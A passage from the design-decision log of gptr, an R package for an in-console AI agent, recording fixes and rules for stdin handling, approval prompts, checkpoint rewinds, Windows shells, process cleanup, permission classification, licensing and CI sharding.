- Rule: `gptr_checkpoints()$time` is local time (`tzone ""`; parsed from the UTC entry timestamp);
  the console's `/checkpoints` prints the footer `Undo with /undo, or /rewind <turn>.`
  (`gptr_checkpoints()` keeps its R footer).
- Contract-visible: 04 sections 6.5 `gptr_checkpoints()`, 6.6 `gptr_describe()` built-in methods;
  `?gptr_describe`, `?gptr_rewind`.
- Tests: env-describe (a one-layer ggplot; flat, filler, nested and S7 (`meta`) patchworks; a
  session and its children; an environment with one promise; 16 registered methods), ckpt-rewind
  (`tzone ""`; the /checkpoints footer). Evidence: progress/P26.md Task 36.

## D-216 - P26 programs run with system() or system2() share the console's terminal: a prompt rule, not a fix (2026-10-18)
- Rule: agent code is evaluated in the R process, so a child of `system()` or `system2()` inherits
  R's stdin, the console's terminal; one that reads stdin blocks the reactor and consumes typed
  lines. Without compiled code (v1) gptr cannot point fd 0 elsewhere, so the `<r_session>` core
  gains the line `- system() and system2() children
  read the user's terminal: use system2(..., stdin = nullfile()) instead of system().` before its
  closing line (03 section 7.3), and `?peter` says the same. `system(input = )` is not offered: R
  prefixes `< file` to the command, so only the first command of a compound line
  (`cd dir && pandoc ...`) is redirected; `system2()` appends it, so with shell operators in `args`
  only the last command is, and a compound line needs
  `system2("sh", c("-c", shQuote(cmd)), stdin = nullfile())` or `peter$sh()`.
  `peter$sh()`/`peter$bg()` children already read the null device (processx).
- Gap: the minimal preset (the default for defined agents, fan-out and team children) renders no
  `<r_session>`, so its agents are told neither this line nor the `readline()`/`q()` line beside it;
  the minimal static prefix (1,262, 03 section 12.1) is unchanged.
- Contract-visible: 03 sections 7.3 `<r_session>` (13 lines) and 12.4 (27 more o200k tokens, within
  its 500 budget and the 12.7 static-prefix gate: standard_core 2,378 of 2,381); the 11 golden rows
  already over their prefix gate at base grow by 27 and ns10-mcp-catalog newly exceeds its own
  (2,895 at base, 2,922 > 2,896), so baseline.csv needs one re-baseline at integration; `?peter`.
- Tests: prompt-text (the line), northstar and bench-context/prompt-sections (composition byte for
  byte); `dev/bench/tokens/run.R --check` (the prefix gate). Evidence: progress/P26.md Task 37.
- Amended by D-253 (R16): the line says `use peter$sh() instead`, as a `system2()` child's output
  never reaches the model; same 27 tokens.

## D-220 - P26 A pasted block never answers a question; pasted fences are read at once (2026-10-18)
- Rule: `ui_console_read()` (approvals, choices, input) asks again when the REPL's reader finds
  lines waiting after an answer: the answer and the lines (a paste) are dropped with one
  `A pasted block is not an answer (N
  lines dropped).` line; this is no invalid answer (D-188). Amends D-184/IC-75 ("fences never
  poll"): a `"""` block or fence takes each line from the lines waiting on fd 0 before a `... ` read
  (none while `rd$held` or `rd$typed` holds lines); the waiting lines after its closer stay in
  `rd$held`, read first and unechoed, so the next input joins them like any paste (hint, `... `),
  never one turn per line. A paste's last line without a newline is never waiting (the tty holds it
  until Enter; pure R cannot peek at it), so a two-line paste without a final newline still answers
  with its first line. The pause menu (`console_ask()`) and `gptr_confirm()` are unchanged.
- Contract-visible: IC-75; 03 section 6.17; P26 Task 2; `?peter`, console vignette.
- Tests: test-console-ui.R (paste at an approval through the REPL), test-console-repl.R (blocks,
  macOS pty child). Evidence: progress/P26.md Task 19.

## D-221 - P26 The terminal does not echo type-ahead while a console call runs (2026-10-18)
- Rule: in a terminal REPL (IC-76 scope) `console_send()` saves the tty modes (`tty_modes()`,
  `stty -g` on fd 0), sets `-echo` for the call and restores them on exit, error and interrupt
  included; canonical mode stays, so typed lines still arrive whole. A typed line shows once, in its
  steering or held-lines notice; a partial line shows at the next prompt. Amends P26 Task 4 ("typing
  stays visible") and IC-76's echo limit.
- Triage correction: R's readline (CRAN macOS, readline 5.2) shows nothing typed when the tty's echo
  is off at its start (pty check), so `gptr_readline()` reads with the saved modes while
  `the$tty_modes` is set and sets `-echo` again after the read: approvals, choices, the pause menu
  and `gptr_confirm()` echo as before. R code a tool runs that reads the console (`readline()`,
  `menu()`, `browser()`) reads without echo.
- Not changed: a notice still ends the streamed row (the answer goes on in the next row), so the pty
  test compares the answer's text, not its rows, with an undisturbed render. R ending during a call
  (`q()`, a crash, a kill) runs no restore, so the terminal keeps `-echo` (IC-76 Limits).
- Contract-visible: IC-76; 04 section 7.1 wrapper row; 03 sections 2.2 rule 5 and 6.17; P26 Task 4;
  `?peter`, console vignette.
- Tests: test-console-typing.R (mocked stty around console_send(), gptr_readline(), pty child).
  Evidence: progress/P26.md Task 21.

## D-222 - P26 The approval prompt shows at most five flagged calls, one per line; [a] needs a rule (2026-10-18)
- Rule: amends IC-53 item 8 and D-187 ("lists every flagged call", joined by `; `): the one-line
  prompt shows the flagged calls one per line, highest level first, each line
  (`[level category] call`) cut to the console width, at most 5, then `(+N more; ? shows all)`; the
  detail view lists them all, highest level first. A request path that is absolute shows normalised,
  relative to the project inside it. `[a]`/`[p]` are offered only when the request carries a
  `suggested_rule`; else `a`/`p` say `no rule covers these calls` (IC-77 item 3), so an object
  overwrite (no rule) no longer offers `(a rule for these calls)` and records nothing. A risk
  without a label shows `(level N)`, not `(level N: )`.
- Triage correction: normalising the request's risk in `perm_decide()` (`risk_norm()`) breaks the
  layering (L2 `agent-dispatch.R` may not call L4 `perm-classify.R`; test-arch-layers), so a tool's
  own risk record still reaches the UI without `label` (04 section 7.11 says `<gptr_risk>`); the
  `reason` line names the label.
- Contract-visible: IC-53 item 8, IC-77 item 3, 04 `builtin_ui` row, 03 section 6.8.3; console
  vignette.
- Tests: test-console-ui.R (40-column fit and cap, project-relative path, no empty label, no [a]
  without a rule), test-console-repl.R (stdin prompt). Evidence: progress/P26.md Task 24.

## D-223 - P26 Result lines wrap; a failed r call lists its objects; write paths are project-relative (2026-10-18)
- Rule: amends D-187 ("Result lines: four spaces; an error shows `details$error`") and P26 Task 5: a
  result line that does not fit wraps at the content width, continuation rows keep its indentation
  (a word wider than the width is still cut; a wrapped line loses its runs of spaces, as in an
  `edit` diff line or between object-change groups). An error shows its message wrapped to at most 6
  rows, then an ellipsis row (the triage's "3 lines" cannot show a 200-character error at 60
  columns, 4 rows, in full); an `r` error, in the loop or served to a CLI route, then shows its
  object changes (`+ res`), so a failed call says what it left behind. `write` shows
  `path_rel(details$path)` and the byte count. A tool's own `render()` lines wrap the same way.
- Contract-visible: console display only; 03 section 6.17.
- Tests: test-console-render.R (error then `+ res` in the loop and served to a CLI route,
  `wrote analysis.R
  (5,123 bytes)`, a 200-character error at 60 columns in full, 8 error lines and a 2,600-character
  one cut to 6 rows, another tool's `details$objects` ignored). Evidence: progress/P26.md Task 26.

## D-224 - P26 Sub-agent failure lines give the reason and (k/N); nested calls are numbered (2026-10-18)
- Rule: amends IC-77 item 4 and D-188 (`failed: <status>`; a nested call's label is its quoted
  prompt): a shown sub-agent's end reads `  sub-agent <agent> failed (k/N): <reason>`, the first
  line of the `agent_end` reason (the run's condition message), else its status; `(k/N)` as for
  `done`. Every sub-agent line is cut to the console width with an ellipsis. A nested `peter()`
  call's label ends ` #k`, its place among the parent run's children (`run$children`, fan-out and
  team children included; a continued child keeps its number), so loop iterations with one prompt
  differ in prompts, questions and progress lines; without a parent run, no number.
- Contract-visible: IC-77 item 4, 04 section 7.11 `agent`, 03 sections 6.8.3 and 6.17; teams
  vignette.
- Tests: test-console-render.R (a fan-out whose children fail with `no_key`; no reason),
  test-console-ui.R (two sequential nested calls with one prompt), test-gptr-gateway.R (loop
  labels). Evidence: progress/P26.md Task 27.

## D-225 - P26 Command output and long prompts keep the console margin; interrupt notices start a line (2026-10-18)
- Rule: amends D-186 and IC-75 ("a prompt over 200 bytes is printed whole"): `console_out()`
  (slash-command results, a printed console value, the manual-setup lines) and the long-prompt
  branch of `gptr_readline()` write through `gptr_message_write(margin = TRUE)`, so their lines get
  the margin and a line that does not fit is word-wrapped at width - 4 with its indentation,
  measured without colour codes as for D-223's result lines (one helper, `console_wrap()`; the
  prompt's own leading blanks are dropped first, so a padded question is not indented twice). In the
  margin that branch also takes a prompt wider than the content row (a `gptr_confirm()` question
  under 200 bytes), and the answer is read after `  > `; without a margin nothing changes. `/env`
  lines lose their own two blanks (the banner adds them), so in the margin they sit at column 2.
  Listings that commands print (`/checkpoints`, `/resume`, `/skills`, `/mcp`, `/permissions`;
  `/cost` prints D-206's lines) go through `print_lines()`, which formats at the content width
  (`width` and `cli.width`), so rows are not wrapped again. `/help` lays out commands and input
  forms with `formatDL()` at the content width (the console width without a margin): a description
  wraps under its column (commands' at column 17, was 16). The idle-prompt Ctrl-C notice and the
  pause-menu notice start with a line end (a pause after a cleared waiting row shows one more blank
  row; accepted so that an echoed `^C` or the prompt never joins the notice). `/status` and
  `/resume` say `1 turn`; the banner's sentence ends with a period.
- Contract-visible: console display only; IC-75, the `gptr_readline()` row of 04 section 7.1, 03
  section 6.17.
- Tests: test-console-commands.R (/help at width 60 in the margin: every line indented, none wider,
  no split word, descriptions in one column; `/mode`; `/env` at column 2; `/resume` formatted at 56;
  `1 turn`), test-utils-options.R (a padded 300-byte prompt wrapped once in the margin and an
  83-byte one at width 60, both read after `  > `; a fitting prompt read with it),
  test-console-repl.R (the idle notice follows a line end; banner period; banner objects at column
  2), test-console-interrupt.R (the pause notice follows a line end). Evidence: progress/P26.md
  Task 30.

## D-226 - P26 /model and /status name a CLI default's model; suggestions keep the typed provider (2026-10-18)
- Rule: `/model` (no argument) and `/status` show a built-in CLI's (claude, codex) `default` with
  the full id the CLI gets (`claude-cli/default (claude-sonnet-5-5)`, 04 section 11.10), through
  P20's `pcli_default_model()`, a new console contract edge of the layering test
  (`cmd_model_label()`); another CLI adapter's `default` is shown as typed. An unknown reference
  that starts with a known `provider/` (a provider id or alias) gets its `adist()` suggestions from
  that provider's references only (`versa/gpt-9` suggests `versa/...`); other references are
  compared with the whole catalog as before.
- Contract-visible: console display and `gptr_error_unknown_model$suggestions`; 03 section 8.4, the
  `model_resolve()` row of 04 section 7.5, IC-79 in 04 section 15.9.
- Tests: test-console-commands.R (`/model` and `/status` before and after the first prompt on the
  fake CLI's `default`; a full id and another CLI adapter's `default` unchanged),
  test-catalog-models.R (`versa/gpt-9-nonexistent`, `versa/`, `versa/gpt-9:high` suggest the three
  versa models). Evidence: progress/P26.md Task 35.

## D-227 - P26 Live smoke: tokens in count cache writes; a rewind rebases workspace_changes (2026-10-18)
- Rule: `format_usage()` (`/cost`, the `gptr_usage()` and `print()` footers) counts input, cache
  reads and cache writes as tokens in, as `usage_prompt_tokens()` does. It left out cache writes, so
  a request whose prompt was written to the cache read `2 tokens in` (a fresh claude-cli child) or
  `3 tokens in` (a Versa sub-agent).
- Rule: builtin:workspace handles `session_tree`. After a rewind that moves the conversation
  (`restore` `all` or `conversation`), the next `<workspace_changes>` is measured from the restored
  workspace, and the expressions the user ran are still reported. Before, `/undo` sent
  `- undo_probe` for an object the rewound conversation never saw, and the claude-cli agent read it
  as a listed object. A workspace-only rewind keeps the conversation, so its removals are still
  reported. An object the user changed between the undone turn and the rewind is reported only
  through `user ran:`.
- Contract-visible: `/cost` and usage footers; `<workspace_changes>` after a rewind (04
  section 7.9).
- Tests: test-console-commands.R (`/cost` with cache writes), test-ckpt-rewind.R (no
  `<workspace_changes>` after an undo; `- probe` after a workspace-only rewind), test-env-snapshot.R
  (the hooks). Evidence: progress/P26.md Live smoke.

## D-228 - P16 per-turn explicit rows of walked paths are relative (2026-10-18)
- Rule: in per-turn scan mode (after a walk slower than `gptr.checkpoint_scan_budget`),
  `ckpt_files_explicit()` records a predicted path the walk covers (`ckpt_walked()` not NA) relative
  to the fragment root (`abs = FALSE`), as the walk does; a predicted path outside the walk stays
  absolute. This follows P16 Task 5's row rule (paths inside the walked root are relative) and
  replaces the plan test's `expect_true(frag2$files[[1L]]$abs)`. Before, one file was two `/undo`
  items (`file <abs>` and `file a.txt`) and the dry run found a conflict (#37 on windows-latest
  release, CRAN mode, job 117848217386).
- Contract-visible: rewind item names and `gptr_rewind(preview = TRUE)` items in per-turn mode; no
  section amended.
- Tests: test-ckpt-files.R (the per-turn and FIFO rows expect `R/b.R` and `supervisor_stdin`; the
  outside-project row stays absolute); test-ckpt-rewind.R "a file is one /undo item when the
  request's scan budget is spent (#37)" (budget -1) and the #37 test in walk mode (budget `Inf`).
  Evidence: progress/fixes.md Task CI-43.

## D-229 - P22 the Windows cmd route runs its line in a cmd started after chcp 65001 (2026-10-18)
- Rule: `shell_cmd(line, comspec)` (the cmd fallback of `shell_resolve()` and the knit `cmd` engine)
  returns `list(command = <COMSPEC>, args, env)`: verbatim args
  `/d /v:on /s /c "chcp 65001 >nul & "<COMSPEC>" /d /s /c
  !GPTR_SHELL_CMD!"` and `env = c(GPTR_SHELL_CMD = "\"<line>\"")`. The inner cmd starts after chcp,
  so it writes UTF-8, and it alone parses the line, as `cmd /d /s /c "<line>"` did (delayed
  expansion does not rescan the value: community parse rules, not Microsoft documentation).
  `bridge_exec()` and `bridge_bg()` set the target's `env`; a caller's `GPTR_SHELL_CMD` is refused
  as a duplicate, and the line's descendants inherit it. Before, chcp and the line shared one `/c`
  line and the output kept the OEM code page (`caf\x82 ??`, run 39193453652).
- Contract-visible: 04 section 7.4 `shell_resolve(cmd)` row and 03 section 6.7 amended (a cmd target
  carries `env`); 04 section 3.2 lists `GPTR_SHELL_CMD`.
- Tests: test-proc-spawn.R "shell_resolve() uses /bin/sh on Unix and Git Bash, PowerShell or cmd on
  Windows"; test-bridge-sh.R "the env of a resolved shell reaches the children of peter$sh() and
  peter$bg()" and the Windows PowerShell/cmd test; test-bridge-lang.R the cmd and powershell
  engines. Evidence: progress/fixes.md Task CI-49.

## D-230 - P23 the owned headless Chrome binds DevTools port 0 (2026-10-19)
- Rule: `artifact_browser_launch()` passes `--remote-debugging-port=0`. Readiness reads the port
  from the one `DevTools listening on ws://127.0.0.1:<port>/devtools/browser/<id>` line of the owned
  process's private stderr log, admits it only in 1-65535 and records it (`owner$set_port()`;
  `get_port()` is NA before); later identity checks use it. One announcement, loopback IPv4, a live
  process, the 10 s deadline and the 1 MiB log limit are unchanged. `--remote-allow-origins` is no
  longer passed (the R websocket client sends no Origin header) and stays reserved. Before,
  `port_candidates(1L)` could fall in a Windows excluded port range: Chrome's one bind failed with
  WSAEACCES (`0x271D`) and Chrome stayed alive without an endpoint (rscript-native job
  117897297705).
- Contract-visible: IC-61 amended (the DevTools port comes from the system, not `port_candidates()`;
  no RNG draw).
- Tests: test-artifact-browser-launch.R "artifact browser readiness requires its exact live endpoint
  within the startup budget" (`port_zero`, `port_range`, `port_max`) and the launch argv;
  test-artifact-app.R "artifact_serve() publishes a loopback port and serves only requests with the
  token" (a held first candidate). Evidence: progress/fixes.md Task CI-59.

## D-231 - P01/P10 Windows dangling links: listed entries without followed metadata read as absent (2026-10-19)
- Rule: R's Windows `stat()` succeeds on a dangling link, so `file.exists()` is TRUE and
  `file.info()` warns "cannot open file" with NA times; `Sys.readlink()` is always "" (`do_readlink`
  needs `HAVE_READLINK`). Hosted 2c9b6a4.
  1. `path_info()` (`R/utils-paths.R`) is `file.info(extra_cols = FALSE)` with that warning muffled
     and NA-time rows made all NA, as POSIX gives them; `path_dangling()` is an NA time plus, on
     POSIX, a readlink target (`path_is_link()`, exact) and, on Windows, where readlink has none,
     `path_listed()` (the final component listed in its directory, case folded as NTFS does).
  2. Refused before any write: by `resolve_link_target()` (write, edit, `patch_key()`), before its
     Windows existence shortcut; by `scrub_lock()` at the root or lock root, with a link at either
     (`path_is_link()`); by `wire_log_path()` at or above the log path.
  3. Absent: readers, the read, edit and grep tools, the walker and `ls`, the files checkpointer,
     `@file`, document arguments and cache, image checks, `scrub_walk()`, `doc_sidecar_read()` and
     `write_atomic()` use `path_info()`; gptr's own stores keep base reads, the trust gate
     `file.exists()`. POSIX keeps origin/main's rule (a readlink target without followed metadata),
     so `wire_log_path()` and `scrub_lock()` are unchanged there (CI-68).
- Contract-visible: on Windows a dangling link gets POSIX's answers (read and edit `ENOENT`, grep
  "Path not found", `ls` drops it, `dotenv_discover()` skips it); no section amended. Open: the
  other `file.exists()` guards.
- Tests: test-utils-paths.R (3), test-tool-write.R, test-windows-security.R (2), test-http-reactor.R
  (2), test-auth-redact.R, test-doc-io.R. Evidence: progress/fixes.md Tasks CI-36..CI-38, CI-48,
  CI-51, CI-52, CI-60, CI-61, CI-68.

## D-232 - P15/P16 gptr's own document writes are no turn's change (2026-10-18)
- Rule: `doc_own_write(path, write)` runs every disk write of a document (`doc_write()`) and an IDE
  backend's save of a clean buffer (`doc_ide_upsert()`) through the P16 service
  `checkpoint.own_write`: a file tracker that saw the document just before (`ckpt_as_scanned()`)
  takes the new content without recording it; without builtin:checkpoints the write runs alone.
  Before, the agent_end turn scan (per-turn mode, every CLI route) recorded the block write, so a
  rewind deleted the undone blocks instead of marking them inert. Residuals: an edit the tracker has
  not scanned is recorded together with the write; a detached copy of a session shell records the
  write at its next scan; a block written into a dirty IDE buffer is saved later as a user edit.
- Contract-visible: 04 sections 7.0 and 7.16 (`checkpoint.own_write`, added with the fix).
- Tests: test-ckpt-rewind.R "a turn's file scan never records gptr's own block writes (spent
  budget, CLI route)"; test-ckpt-files.R "gptr's own writes are no turn's change; an edit the tracker
  has not seen still is"; test-doc-io.R (the RStudio save runs inside the service). Evidence:
  progress/fixes.md Task CI-54.

## D-233 - P04 kill_all() kills the descendants it recorded before the interrupt; a macOS limit (2026-10-18)
- Rule: for a live process `kill_all()` records its descendants by parent link (`proc_children()`)
  before `$interrupt()` and, after the marker kills, Windows `taskkill` and `$kill()`, kills those
  handles (`proc_kill_signalled()`) and waits for them with the rest; ps handles carry the creation
  time, so a reused pid is never signalled. No bound, grace or deadline changes. Before, on macOS a
  shell ended by SIGINT left its background children running under launchd: ps reads no environment
  of system binaries, so the marker kills missed them, and processx's `$kill()` does not signal the
  group of a reaped leader.
- Rule: `proc_children(p)` is `ps::ps_children(recursive = TRUE)` of ps's own handle of the pid
  (`ps::ps_handle(p$get_pid())`), kept only while processx still reads the child alive (the pid
  named it throughout). Not `p$as_ps_handle()`: on Linux processx stamps a child with the boot time
  it reads at the spawn, ps times every process with the one it read first, and `ps_children()`
  drops a descendant timed before the parent's stamp, as were all of a shell's background jobs
  forked in its first clock tick (hosted ubuntu, CI-69).
- Rule: the owned headless Chrome's `close()` records the browser's descendants with
  `proc_children()` before SIGTERM, and `release()` waits for them within the remaining 10 s close
  deadline before removing the profile; one still running or unknown raises "The owned headless
  browser family did not finish cleanup." and keeps the profile for a retry. Chrome's helpers carry
  no readable marker (Linux `setproctitle()` zeroes their environment block, macOS ps reads none),
  so the profile was removed while they still wrote in it (hosted ubuntu, CI-64). Without a deadline
  (the startup unwind, the retained cleanup job) `release()` keeps its single check.
- Amended by D-271 (FIX-35): `release()` waits at most 2 s for them, kills those still running and
  waits for them in the rest of the deadline, as a helper starved under load outlasted the 10 s.
- Limitation (macOS): the background children of a shell that exits by itself, and system binaries
  left by a dead parent (`proc_sweep()`), stay unreachable: no parent link and no readable marker.
- Contract-visible: 04 section 7.4 `kill_all()` row and 03 section 6.7 amended (the recorded
  descendants are killed last; the order of the other steps is kept).
- Tests: test-bridge-sh.R "a background command line runs in the shell and kill() stops its process
  tree" (macOS skip removed) and the timeout test; test-proc-supervise.R "proc_children() follows
  parent links from ps's own handle while the parent lives"; test-artifact-browser-launch.R
  "artifact browser close waits for its unmarked helpers before removing the profile". Evidence:
  progress/fixes.md Tasks CI-47, CI-64, CI-69.

## D-234 - P03 Windows allowlist children also get LOGONSERVER and USERDOMAIN (2026-10-18)
- Rule: processx copies `LOGONSERVER` and `USERDOMAIN` from the parent into every Windows child
  whose environment lacks them (`required_vars` in `src/win/processx.c`, as libuv does for Node
  children), so `child_env("mcp")` and the other allowlist profiles reach Windows children with
  those two names on top. Neither is a secret; gptr keeps them.
- Contract-visible: 03 section 6.5's `mcp` strict allowlist holds exactly on Unix; on Windows these
  two names are added by processx; no section amended.
- Tests: test-auth-childenv.R "an mcp child gets exactly the documented base variables its parent
  defines". Evidence: progress/fixes.md Task CI-41.

## D-235 - P04 the PowerShell route resolves a bare name as cmd does and returns the last status (2026-10-19)
- Rule: `shell_ps_encode()` (`R/proc-spawn.R`: the PowerShell route of `shell_resolve()`, so
  `peter$sh()` and `peter$bg()`, the knit `powershell` engine and the stdin ACL verifier) wraps the
  line in:
  1. a postfix `if ($?) { exit 0 }; if ($LASTEXITCODE) { exit $LASTEXITCODE }; exit 1`: status 0
     when the line's last command succeeded, else the last native exit code if nonzero, else 1. P04
     Task 7's postfix read `$LASTEXITCODE` first, so an earlier native failure overrode a last
     command that succeeded (`cmd /c exit 4; Write-Output ok` exited 4).
  2. on Windows only (`$IsWindows -ne $false`: pwsh on Windows, and Windows PowerShell 5.1, which
     leaves it unset), a `PostCommandLookupAction`: a lookup that resolved to an Application without
     an extension takes the first Application of that name with one
     (`Get-Command -CommandType Application -All`, PowerShell's PATH order), or none, so the name is
     not found ("not recognized", status 1), as in cmd; an explicit path to an extensionless file
     fails the same way. A name with an extension, and a lookup that resolved to a program with one,
     are unchanged. PowerShell ranks the bare name last only within each PATH directory, so Rtools'
     extensionless MSYS2 `usr/bin/cmd` (first on PATH under R CMD) shadowed `cmd.exe`, and
     PowerShell opened it with ShellExecute without waiting: `cmd /c exit 4` returned 0 (diagnostic
     job 118000300246).
  The argv, bounds and deadlines are unchanged; the verifier's bootstrap stays under its 9998-byte
  limit.
- Contract-visible: 04 section 7.4 `shell_resolve(cmd)` row and 03 section 6.7 amended. Open: a name
  with a non-PATHEXT extension is still opened with ShellExecute; no test runs the hook's Unix
  branch.
- Tests: test-bridge-sh.R "without Git Bash a Windows command line runs in PowerShell, else in cmd"
  (an extensionless `cmd` first on PATH; pwsh and Windows PowerShell 5.1; the last status;
  `gptr-none`); test-proc-writer-runtime.R (the bootstrap size). Evidence: progress/fixes.md Tasks
  CI-50, CI-66.

## D-236 - Authors: contributors listed; pi credited outside Authors@R (2026-10-19)
- Rule: `Authors@R` lists the maintainer and the contributors Tianlu Zhu (UI/UX polishing and CI/CD)
  and Gianmarco Bellucci (testing). Mario Zechner, whose pi agent inspired gptr and whose
  MIT-licensed text gptr's tool descriptions and templates derive from, is credited in
  `inst/COPYRIGHTS` (through `Copyright: file inst/COPYRIGHTS`, as models.dev and gitleaks already
  are) and in the README acknowledgements on the site's home page, instead of as `ctb, cph` (amends
  cran-4 in spec 06). The site's Authors page lists only these three people, each linked to the
  email in `Authors@R`; Gianmarco Bellucci's entry carries his ORCID (2026-10-20).
- Tests: test-zzz.R (IC-72), dev/release/tests/test-pkgdown.R.

## D-237 - License: the Apache License 2.0 replaces MIT (2026-10-20)
- Rule: gptr is licensed under the Apache License 2.0: `License: Apache License (== 2.0)`, a
  standard license, so the package has no `LICENSE` file; `LICENSE.md` (build-ignored) holds the
  full text. Third-party MIT notices for derived material (pi, models.dev, gitleaks) stay in
  `inst/COPYRIGHTS`, as the MIT license requires. gptr 0.7.0 was MIT-licensed; NEWS.md and
  cran-comments.md say so, and the README's License section states the Apache License 2.0. Amends
  P01 and IC-72, architecture section 9, spec 05 P01 and research 13 C-05; the bundled skills and
  toy test packages now say Apache-2.0 too.
- Consent: contributor Tianlu Zhu, whose code was contributed under MIT, agreed to the Apache
  License 2.0 (2026-10-20). inst/COPYRIGHTS also gains the MIT notice of
  typesafe-ai/system-one-adapter-python, whose prompt and schema `R/s1-emulate.R` follows.
- Tests: test-zzz.R (IC-72), dev/release/tests (site-stage, examples, precompute),
  dev/ci/test-exact-source.py.

## D-238 - P11 unresolved read paths, process output files and background processes ask first (2026-10-20)
- Rule: a read whose path the classifier cannot resolve (`unknown`, `wildcard`) is level 1, as
  `outside` is; `file()`, `gzfile()`, `bzfile()` and `xzfile()` fold to their description path, and
  an unknown SQL or Python string literal stays 0. A `stdout` or `stderr` file of a process call
  (system2, processx::run, callr) is a `file_write` row classified by its path. `wait` other than
  TRUE, or a lone shell `&`, adds a level-2 `process` row; so does `&>`, which dash and POSIX sh
  read as `&` then `>` (stricter than bash). system2()'s `stdout` or `stderr` "|" or "2>&1" is a
  file name. md5sum, dir.exists, file.access and file_test read their path argument, and
  `tools::Rd2txt(out =)` is a file_write. A `file://` word is its local path, `path_norm()` resolves
  `~name` to that user's home, and a `git -C` directory is read. A function passed to aggregate() or
  reorder() is walked as each of their S3 methods matches the call, as are the `ties` of approx,
  approxfun, spline, splinefun and stepfun and the `fn` and `gr` of optim and optimHess (both now
  listed read-only, as stepfun is). The CRAN-readiness audit found that manual mode ran these at
  level 0 without asking.
- Level changes: computed read paths (`read.csv(here::here(...))`, `readLines(system.file(...))`),
  `$VAR` operands and option values, and paths the locale cannot translate now ask; plan mode
  refuses `peter$read()` of a computed path; `command -v git &>/dev/null` 0 -> 2; md5sum,
  dir.exists, file.access and file_test outside the project 0 -> 1; `Rd2txt("x.Rd", "keep.txt")` and
  `aggregate(len ~ supp, data = d, file.create)` 0 -> 2. Reported to the maintainer 2026-10-20.
- Tests: test-perm-classify.R (new blocks; three D-061 cases move from 0 to 1), test-auth-secrets.R.

## D-239 - CI: Windows R CMD check runs as four shards per R version behind per-version gates (2026-10-20)
- Rule: the Windows rows of `R-CMD-check.yaml` (release, oldrel-4) move to
  `.github/workflows/Windows-check.yaml`, where each runs as four serial `R CMD check --as-cran`
  shards `windows-latest (<r>, shard <n>/4)` with the rows' environment, Python provisioning and
  Status-line guard (one job per version took 36 to 56 minutes in October 2026; the slowest shard
  takes about 23). `GPTR_CI_TEST_SHARD=<n>/4` (`tests/testthat/ci-shard.R`) makes `tests/testthat.R`
  run every fourth ordinary test file, sorted, from the n-th, and fail unless each of those files
  recorded a test result (so a test file skips inside `test_that()`, not at file level); the native
  entries `tests/native-*.R` run in shard 1 only. Unset, a check is shard 1/1, the whole suite, as
  before.
- Rule: the required contexts `windows-latest (release)` and `windows-latest (oldrel-4)` are Ubuntu
  gate jobs that always run after the shards (a skipped required check would count as passing) and
  pass only when the latest attempt of each of their version's four shards recorded `success` in its
  `windows-status-<r>-<n>` artifact. Every attempt records its job status, so a failed re-run
  replaces an earlier pass, and "Re-run failed jobs" keeps the passed shards' records.
- Amended by CI-107 (2026-10-30): Windows release runs as ten serial shards
  `windows-latest (release, shard <n>/10)` without vignettes, examples or R's code analysis (the
  cran and oldrel-4 jobs check the whole package), and `windows-latest (oldrel-4)` is one check
  with CRAN's test list. The gate `windows-latest (release)` passes only when `needs.shards.result`
  is `success`, which counts the latest attempt of each shard, in place of the status artifacts.
  `GPTR_CI_TEST_SHARD` shards the full-suite lanes of every OS (Ubuntu `LC_ALL=C` 4, macOS 5, the
  connection gate 9), the native list stays Windows-only, and a shard's log names each file with
  its time. Tests: test-zzz.R "each check main requires is the name of exactly one hosted job
  (CI-107)" and "each sharded lane's required context gates the latest attempt of its shards
  (CI-107)".
- Amended by CI-108 (2026-11-03): shards split the files by each file's measured seconds on the
  shard's OS (slowest first, to the least-loaded shard; shard 1 starts with the seconds of the work
  only it does), and macOS runs 10 shards, two full waves of the five GitHub runs at once; Windows
  release runs 12 and the connection gate 9.
- Contract-visible: none. Amends architecture section 3.5, spec 05 P01, 00-index section 5.1, P25
  Task 15 and P27 A1-A2: both workflows must pass.
- Tests: test-zzz.R "the CI workflow mirrors CRAN ...", "hosted CI jobs are bounded ...", "Windows
  CI shards run each ordinary test file once ...", "each required Windows context gates ...", "the
  hosted jobs have time for the whole suite (CI-19)".

## D-240 - Tests: CRAN runs a fixed list of fast tests (2026-10-20)
- Rule: with `NOT_CRAN` not `"true"`, `tests/testthat.R` runs only a fixed list of 65 test files (66
  since P28 Task 16 added the pure `console-input`): the `perm-*`, `auth-redact` and `auth-secrets`
  files and those keeping more than five running blocks under the block rule. In those files a
  `test_that()` block starts with `skip_on_cran()` when it took 25 ms or more in a local CRAN-mode
  run or 50 ms or more on GitHub's windows-latest (R-devel or R-release), except the file's fastest
  block; in the security files only blocks of 500 ms or more on Windows skip. GitHub Actions runs
  the whole suite. win-builder needed 13 to 29 minutes for the CRAN-mode tests before this rule and
  3.3 with the block rule alone, which left the whole check at CRAN's 10-minute budget, because
  skipped blocks and sourced files still cost time.
- Amended by CI-93 (2026-10-25): the list holds 35 files and 12 more blocks skip, 4 of them by
  CI-95. A trim measured in CRAN mode dropped files and skipped slow blocks, those saving the most
  time per CRAN-covered function lost first, keeping, for every R file a CRAN test reached (115 of
  125), CRAN tests of at least a quarter of its CRAN-covered functions. The security files keep
  their blocks under 500 ms on Windows by run 40206216160, and the four over it skip (CI-95). At
  CI-95, on macOS the CRAN-mode tests take 37% less time; 2,185 of the 2,441 CRAN-covered functions
  stay covered.
- Tests: tests/testthat.R (the list); 845 block skips in the listed files.

## D-241 - P04 the Windows stdin writer retries a refused chunk read until the delivery deadline (2026-10-21)
- Rule (IC-60, D-019 item 5; P04 `R/proc-spawn.R`, `R/http-reactor.R`):
  1. When the owned Windows stdin writer's `readBin()` of a published chunk fails (on hosted Windows
     it failed for full-size, 65536-byte chunks; a transient open refusal is inferred, not
     observed), the writer returns to its poll for that chunk after 0.05 s: it checks that the
     parent and target still run, validates the mailbox for that chunk, takes the size again and
     reads. The read's warning is muffled and its error caught, because under `warn = 2` R 4.2's
     `file()` leaks the connection of a refused open whose warning became an error (R 4.3 cleans it
     up, PR#18491). There is no new bound: the parent's no-progress deadline (`gptr.stdin_timeout`)
     still ends a read that never succeeds as the typed `gptr_error_timeout` (`what = "stdin"`) and
     stops the writer. Every other writer step fails at once.
  2. Diagnostics (`3a05693`): a failed writer step exits with status 10 plus its index in
     `proc_writer_steps` (startup, validate_startup, validate_create, create, validate_rename,
     rename, alive, validate_read, read, validate_write, write, unlink, size, length), clear of R's
     statuses 1 and 2 and Windows' abort status 3, and the writer turns warnings into errors. A
